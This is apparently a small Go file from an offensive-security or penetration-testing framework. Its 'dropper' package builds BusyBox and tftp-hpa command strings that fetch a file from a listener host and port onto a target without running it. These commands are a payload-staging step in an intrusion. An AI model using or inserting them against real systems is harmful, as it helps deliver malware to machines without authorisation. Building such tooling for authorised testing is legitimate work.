package dropper

import (
	"fmt"
)

// TFTPBusyboxDownloadOnly downloads a remote file with the BusyBox tftp client without executing it.
func TFTPBusyboxDownloadOnly(lhost string, lport int, downloadFile string, output string) string {
	return fmt.Sprintf("tftp -g -r %s -l %s %s %d", downloadFile, output, lhost, lport)
}

// TFTPHpaDownloadOnly downloads a remote file with the tftp-hpa client without executing it.
func TFTPHpaDownloadOnly(lhost string, lport int, downloadFile string, output string) string {
	return fmt.Sprintf("tftp %s %d -m binary -c get %s %s", lhost, lport, downloadFile, output)
}
